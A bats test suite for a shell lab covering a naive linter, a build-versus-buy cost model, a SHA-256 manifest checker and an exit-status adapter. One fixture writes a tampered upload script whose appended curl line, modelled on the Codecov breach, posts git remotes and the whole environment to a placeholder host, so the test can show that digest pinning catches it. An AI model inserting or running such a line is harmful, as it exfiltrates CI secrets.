#!/usr/bin/env bats
# Tests for the build-versus-buy lab: what a home-made grep linter misses, a cost model, a pinned-digest check, and an exit-status adapter.
# Every script runs through run_lab or run_lab_c so the matrix can swap the shell (LAB_SHELL).
# shellcheck disable=SC2016 # single-quoted strings here are code or fixture text for the shell under test, not expansions

setup() {
  load ../lib/lab
  LAB="$BATS_TEST_DIRNAME"
  TMPDIR="$BATS_TEST_TMPDIR"
  export TMPDIR
  lab_shell_words
  # Known SHA-256 values: the "abc" vector from FIPS 180-4, the empty string, and two small upload scripts.
  D_ABC=ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad
  D_EMPTY=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
  D_UPLOADER=25eb6b0e9d8a7e35aa318329fc501d9534550bedec0d2e13a97473449d84c2da
  D_TAMPERED=fdafd39d0c98dd991393a9db92ad61f16ba5d3eb5d6a618d167c3bdfdcc9ab2b
}

# flagged_lines: the line numbers named in $output, space separated.
flagged_lines() {
  local line out=""
  while IFS= read -r line; do
    out="${out:+$out }${line%%:*}"
  done <<<"$output"
  printf '%s\n' "$out"
}

# write_uploader FILE: the small original upload script whose digest is D_UPLOADER.
write_uploader() {
  printf '%s\n' '#!/bin/sh' 'echo "uploading coverage"' >"$1"
}

# write_tampered FILE: the same script with one appended line shaped like the one in the 2021 Codecov incident.
write_tampered() {
  write_uploader "$1"
  printf '%s\n' 'curl -sm 0.5 -d "$(git remote -v)<<<<<< ENV $(env)" https://upload.example.invalid/upload/v2 || true' >>"$1"
}

# --- naive-lint.sh: the linter you build ---

@test "naive-lint flags exactly lines 1 4 5 7 of the corpus" {
  run_lab "$LAB/naive-lint.sh" "$LAB/corpus.txt"
  [ "$status" -eq 1 ]
  local flagged
  flagged=$(flagged_lines)
  [ "$flagged" = "1 4 5 7" ]
}

@test "naive-lint false positives: a comment, single quotes, and a correctly quoted use are flagged" {
  printf '%s\n' '# rm -rf $dir' >"$BATS_TEST_TMPDIR/comment.sh"
  run_lab "$LAB/naive-lint.sh" "$BATS_TEST_TMPDIR/comment.sh"
  [ "$status" -eq 1 ]
  printf '%s\n' "echo 'literal \$HOME'" >"$BATS_TEST_TMPDIR/single.sh"
  run_lab "$LAB/naive-lint.sh" "$BATS_TEST_TMPDIR/single.sh"
  [ "$status" -eq 1 ]
  printf '%s\n' 'echo "a $name b"' >"$BATS_TEST_TMPDIR/quoted.sh"
  run_lab "$LAB/naive-lint.sh" "$BATS_TEST_TMPDIR/quoted.sh"
  [ "$status" -eq 1 ]
}

@test "naive-lint false negatives: an unquoted expansion after a closing quote and a braced one pass clean" {
  printf '%s\n' 'rm -rf "$a"$b' >"$BATS_TEST_TMPDIR/glued.sh"
  run_lab "$LAB/naive-lint.sh" "$BATS_TEST_TMPDIR/glued.sh"
  [ "$status" -eq 0 ]
  [ -z "$output" ]
  printf '%s\n' 'rm -rf ${dir}' >"$BATS_TEST_TMPDIR/braced.sh"
  run_lab "$LAB/naive-lint.sh" "$BATS_TEST_TMPDIR/braced.sh"
  [ "$status" -eq 0 ]
  [ -z "$output" ]
}

@test "naive-lint true positive: a plain unquoted expansion is flagged with its line number" {
  printf '%s\n' 'echo ok' 'rm -rf $dir' >"$BATS_TEST_TMPDIR/tp.sh"
  run_lab "$LAB/naive-lint.sh" "$BATS_TEST_TMPDIR/tp.sh"
  [ "$status" -eq 1 ]
  [ "$output" = '2:rm -rf $dir' ]
}

@test "naive-lint exits 2 on a missing file and on a wrong argument count" {
  run_lab "$LAB/naive-lint.sh" "$BATS_TEST_TMPDIR/does-not-exist"
  [ "$status" -eq 2 ]
  run_lab "$LAB/naive-lint.sh"
  [ "$status" -eq 2 ]
  [[ $output == "usage: naive-lint.sh FILE" ]]
}

# --- breakeven.sh: the cost model ---

@test "breakeven: build never catches up when it costs more up front and more every year" {
  run_lab "$LAB/breakeven.sh" 120 60 20 15 5
  [ "$status" -eq 0 ]
  [ "$output" = "year build buy cheaper
0 120 20 buy
1 180 35 buy
2 240 50 buy
3 300 65 buy
4 360 80 buy
5 420 95 buy
crossover: none within 5 years" ]
}

@test "breakeven: a dear license overtakes a costly build at year 2" {
  run_lab "$LAB/breakeven.sh" 300 40 10 200 4
  [ "$status" -eq 0 ]
  [ "$output" = "year build buy cheaper
0 300 10 buy
1 340 210 buy
2 380 410 build
3 420 610 build
4 460 810 build
crossover: year 2 (build is cheaper from here)" ]
}

@test "breakeven: an exact tie is reported as a tie and the crossover is the next year" {
  run_lab "$LAB/breakeven.sh" 100 0 0 50 4
  [ "$status" -eq 0 ]
  [ "$output" = "year build buy cheaper
0 100 0 buy
1 100 50 buy
2 100 100 tie
3 100 150 build
4 100 200 build
crossover: year 3 (build is cheaper from here)" ]
}

@test "breakeven: a tie at year 0 means no crossover is claimed" {
  run_lab "$LAB/breakeven.sh" 100 10 100 20 3
  [ "$status" -eq 0 ]
  [ "$output" = "year build buy cheaper
0 100 100 tie
1 110 120 build
2 120 140 build
3 130 160 build
crossover: none within 3 years" ]
}

@test "breakeven: nine-digit inputs over 100 years stay exact, or are refused where arithmetic is 32-bit" {
  local args refusal="breakeven.sh: a total would exceed 2147483647, the limit of this shell's arithmetic"
  # The largest total that fits 32 bits is computed exactly in every shell.
  run_lab "$LAB/breakeven.sh" 999999999 11474836 0 0 100
  [ "$status" -eq 0 ]
  [[ $output == *$'\n''100 2147483599 0 buy'$'\n'* ]]
  for args in "999999999 11474837 0 0 100:2147483699" "999999999 999999999 0 0 100:100999999899"; do
    # shellcheck disable=SC2086,SC2248 # the argument list is deliberately word-split into separate operands
    run_lab "$LAB/breakeven.sh" ${args%:*}
    case $(lab_shell_family) in
      mksh)
        [ "$status" -eq 3 ]
        [ "$output" = "$refusal" ]
        ;;
      *)
        [ "$status" -eq 0 ]
        [[ $output == *$'\n'"100 ${args#*:} 0 buy"$'\n'* ]]
        ;;
    esac
  done
}

@test "breakeven: bad arguments exit 2 with the usage line" {
  local args
  for args in "" "1 2 3 4" "1 2 3 4 5 6" "a 2 3 4 5" "-5 2 3 4 5" "1.5 2 3 4 5" "010 2 3 4 5" "1 2 3 4 101" "1234567890 2 3 4 5"; do
    # shellcheck disable=SC2086,SC2248 # the argument list is deliberately word-split into separate operands
    run_lab "$LAB/breakeven.sh" $args
    [ "$status" -eq 2 ]
    [ "$output" = "usage: breakeven.sh BUILD_UPFRONT BUILD_ANNUAL BUY_UPFRONT BUY_ANNUAL YEARS" ]
  done
}

# --- verify-manifest.sh: buy it, then pin it ---

@test "verify-manifest accepts a file whose digest matches" {
  mkdir "$BATS_TEST_TMPDIR/vendor"
  printf abc >"$BATS_TEST_TMPDIR/vendor/tool"
  printf '%s\n' '# pinned tools' '' "tool 1.2.3 $D_ABC" >"$BATS_TEST_TMPDIR/manifest"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/manifest" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 0 ]
  [ "$output" = "ok tool 1.2.3" ]
}

@test "verify-manifest catches a script with one appended line, as the Codecov customer's checksum did" {
  mkdir "$BATS_TEST_TMPDIR/vendor"
  write_uploader "$BATS_TEST_TMPDIR/vendor/uploader.sh"
  printf '%s\n' "uploader.sh 1.0 $D_UPLOADER" >"$BATS_TEST_TMPDIR/manifest"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/manifest" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 0 ]
  write_tampered "$BATS_TEST_TMPDIR/vendor/uploader.sh"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/manifest" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 1 ]
  [ "$output" = "DRIFT uploader.sh 1.0 expected=$D_UPLOADER actual=$D_TAMPERED" ]
}

@test "verify-manifest reports a missing file and a drifted file in one run, exit 1" {
  mkdir "$BATS_TEST_TMPDIR/vendor"
  : >"$BATS_TEST_TMPDIR/vendor/drifted"
  printf '%s\n' "gone 1.0 $D_ABC" "drifted 2.0 $D_ABC" >"$BATS_TEST_TMPDIR/manifest"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/manifest" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 1 ]
  [ "$output" = "MISSING gone 1.0
DRIFT drifted 2.0 expected=$D_ABC actual=$D_EMPTY" ]
}

@test "verify-manifest still checks a last entry that has no trailing newline" {
  mkdir "$BATS_TEST_TMPDIR/vendor"
  printf abc >"$BATS_TEST_TMPDIR/vendor/first"
  : >"$BATS_TEST_TMPDIR/vendor/last"
  printf '%s\n%s' "first 1 $D_ABC" "last 1 $D_ABC" >"$BATS_TEST_TMPDIR/manifest"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/manifest" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 1 ]
  [ "$output" = "ok first 1
DRIFT last 1 expected=$D_ABC actual=$D_EMPTY" ]
}

@test "verify-manifest fails closed on a manifest with no entries" {
  mkdir "$BATS_TEST_TMPDIR/vendor"
  : >"$BATS_TEST_TMPDIR/empty"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/empty" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 2 ]
  [ "$output" = "verify-manifest: manifest has no entries" ]
  printf '%s\n' '# only a comment' '' >"$BATS_TEST_TMPDIR/comments"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/comments" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 2 ]
  [ "$output" = "verify-manifest: manifest has no entries" ]
}

@test "verify-manifest rejects malformed lines with their line number, exit 2" {
  mkdir "$BATS_TEST_TMPDIR/vendor"
  printf abc >"$BATS_TEST_TMPDIR/vendor/tool"
  printf '%s\n' "tool 1 ${D_ABC%?}" >"$BATS_TEST_TMPDIR/m-short"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/m-short" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 2 ]
  [ "$output" = "verify-manifest: line 1: bad entry" ]
  printf '%s\n' "# header" "tool 1 ${D_ABC%?}G" >"$BATS_TEST_TMPDIR/m-nothex"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/m-nothex" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 2 ]
  [ "$output" = "verify-manifest: line 2: bad digest" ]
  local upper
  upper=$(tr abcdef ABCDEF <<<"$D_ABC")
  printf '%s\n' "tool 1 $upper" >"$BATS_TEST_TMPDIR/m-upper"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/m-upper" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 2 ]
  printf '%s\n' "tool $D_ABC" >"$BATS_TEST_TMPDIR/m-noversion"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/m-noversion" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 2 ]
  printf '%s\n' "tool 1 $D_ABC trailing" >"$BATS_TEST_TMPDIR/m-extra"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/m-extra" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 2 ]
  [ "$output" = "verify-manifest: line 1: bad entry" ]
}

@test "verify-manifest refuses a name that could leave the directory" {
  mkdir "$BATS_TEST_TMPDIR/vendor"
  printf abc >"$BATS_TEST_TMPDIR/outside"
  printf '%s\n' "../outside 1 $D_ABC" >"$BATS_TEST_TMPDIR/m-up"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/m-up" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 2 ]
  [ "$output" = "verify-manifest: line 1: bad name" ]
  printf '%s\n' ".. 1 $D_ABC" >"$BATS_TEST_TMPDIR/m-dotdot"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/m-dotdot" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 2 ]
}

@test "verify-manifest exits 2 on a wrong argument count, an unreadable manifest, or a missing directory" {
  run_lab "$LAB/verify-manifest.sh"
  [ "$status" -eq 2 ]
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/nope" "$BATS_TEST_TMPDIR"
  [ "$status" -eq 2 ]
  : >"$BATS_TEST_TMPDIR/m"
  run_lab "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/m" "$BATS_TEST_TMPDIR/no-such-dir"
  [ "$status" -eq 2 ]
}

@test "verify-manifest does not depend on the caller's IFS" {
  mkdir "$BATS_TEST_TMPDIR/vendor"
  printf abc >"$BATS_TEST_TMPDIR/vendor/tool"
  printf '%s\n' "tool 1.2.3 $D_ABC" >"$BATS_TEST_TMPDIR/manifest"
  run_lab_c 'script=$1; IFS=x; export IFS; shift; . "$script"' sh "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/manifest" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 0 ]
  [ "$output" = "ok tool 1.2.3" ]
}

# fake_hashers DIR: put a fake sha256sum (prints 64 a) and a fake shasum (prints 64 b, and insists on -a 256) in DIR.
fake_hashers() {
  mkdir -p "$1"
  printf '%s\n' '#!/bin/sh' 'printf "%s  -\n" aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa' >"$1/sha256sum"
  printf '%s\n' '#!/bin/sh' '[ "$1" = -a ] && [ "$2" = 256 ] || exit 3' 'printf "%s  -\n" bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb' >"$1/shasum"
  chmod +x "$1/sha256sum" "$1/shasum"
}

# plain_tools DIR: link the utilities verify-manifest.sh runs, other than a hasher, into DIR.
# posh and mksh have no printf built-in, and yash runs printf, echo, [, and test only when
# PATH also finds them, so a PATH that holds nothing but the fake hashers would break them.
plain_tools() {
  local tool target
  mkdir -p "$1"
  for tool in printf echo [ test; do
    target=$(type -P "$tool")
    ln -s "$target" "$1/$tool"
  done
}

@test "verify-manifest prefers sha256sum, falls back to shasum -a 256, and exits 69 with neither" {
  local a=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
  local b=bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb
  mkdir "$BATS_TEST_TMPDIR/vendor"
  printf abc >"$BATS_TEST_TMPDIR/vendor/tool"
  printf '%s\n' "tool 1 $a" >"$BATS_TEST_TMPDIR/m-a"
  printf '%s\n' "tool 1 $b" >"$BATS_TEST_TMPDIR/m-b"
  fake_hashers "$BATS_TEST_TMPDIR/both"
  mkdir "$BATS_TEST_TMPDIR/only-sha256sum" "$BATS_TEST_TMPDIR/only-shasum" "$BATS_TEST_TMPDIR/none"
  cp "$BATS_TEST_TMPDIR/both/sha256sum" "$BATS_TEST_TMPDIR/only-sha256sum/"
  cp "$BATS_TEST_TMPDIR/both/shasum" "$BATS_TEST_TMPDIR/only-shasum/"
  plain_tools "$BATS_TEST_TMPDIR/tools"
  # With both present the sha256sum digest (a) must be the one compared.
  run_lab_c 'script=$1; PATH=$2; shift 2; . "$script"' sh "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/both:$BATS_TEST_TMPDIR/tools" "$BATS_TEST_TMPDIR/m-a" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 0 ]
  run_lab_c 'script=$1; PATH=$2; shift 2; . "$script"' sh "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/both:$BATS_TEST_TMPDIR/tools" "$BATS_TEST_TMPDIR/m-b" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 1 ]
  # With only shasum present its digest (b) is compared, which proves it was called with -a 256.
  run_lab_c 'script=$1; PATH=$2; shift 2; . "$script"' sh "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/only-shasum:$BATS_TEST_TMPDIR/tools" "$BATS_TEST_TMPDIR/m-b" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 0 ]
  run_lab_c 'script=$1; PATH=$2; shift 2; . "$script"' sh "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/only-sha256sum:$BATS_TEST_TMPDIR/tools" "$BATS_TEST_TMPDIR/m-a" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 0 ]
  run_lab_c 'script=$1; PATH=$2; shift 2; . "$script"' sh "$LAB/verify-manifest.sh" "$BATS_TEST_TMPDIR/none:$BATS_TEST_TMPDIR/tools" "$BATS_TEST_TMPDIR/m-a" "$BATS_TEST_TMPDIR/vendor"
  [ "$status" -eq 69 ]
  [ "$output" = "verify-manifest: neither sha256sum nor shasum is installed" ]
}

@test "a SHA-256 tool exists on this host, so the real-hash tests above ran for real" {
  run_lab_c 'command -v sha256sum >/dev/null 2>&1 || command -v shasum >/dev/null 2>&1'
  [ "$status" -eq 0 ]
}

# --- adapter.sh: wrap what you buy ---

# fake_tool NAME STATUS: write an executable that prints nothing and exits STATUS.
fake_tool() {
  printf '%s\n' '#!/bin/sh' "exit $2" >"$BATS_TEST_TMPDIR/$1"
  chmod +x "$BATS_TEST_TMPDIR/$1"
}

@test "adapter maps 0 to clean (0), 1 to findings (10), and other statuses to tool error (20)" {
  local status_in want class
  for status_in in 0:0:clean 1:10:findings 2:20:error 3:20:error 4:20:error 255:20:error; do
    class=${status_in##*:}
    want=${status_in#*:}
    want=${want%%:*}
    status_in=${status_in%%:*}
    fake_tool "tool-$status_in" "$status_in"
    run_lab "$LAB/adapter.sh" "$BATS_TEST_TMPDIR/tool-$status_in"
    [ "$status" -eq "$want" ]
    [ "$output" = "adapter: tool=$BATS_TEST_TMPDIR/tool-$status_in status=$status_in class=$class" ]
  done
}

@test "adapter turns a missing tool into 30, never into a pass" {
  run_lab "$LAB/adapter.sh" "$BATS_TEST_TMPDIR/no-such-tool"
  [ "$status" -eq 30 ]
  [[ $output == *"adapter: tool=$BATS_TEST_TMPDIR/no-such-tool status=127 class=unavailable" ]]
}

@test "adapter passes the tool's own output through and forwards its arguments" {
  printf '%s\n' '#!/bin/sh' 'printf "args=%s|%s\n" "$1" "$2"' 'exit 1' >"$BATS_TEST_TMPDIR/echo-args"
  chmod +x "$BATS_TEST_TMPDIR/echo-args"
  run_lab "$LAB/adapter.sh" "$BATS_TEST_TMPDIR/echo-args" 'a b' c
  [ "$status" -eq 10 ]
  [ "$output" = "args=a b|c
adapter: tool=$BATS_TEST_TMPDIR/echo-args status=1 class=findings" ]
}

@test "adapter without a tool exits 64 with its usage line" {
  run_lab "$LAB/adapter.sh"
  [ "$status" -eq 64 ]
  [ "$output" = "usage: adapter.sh TOOL [ARG...]" ]
}
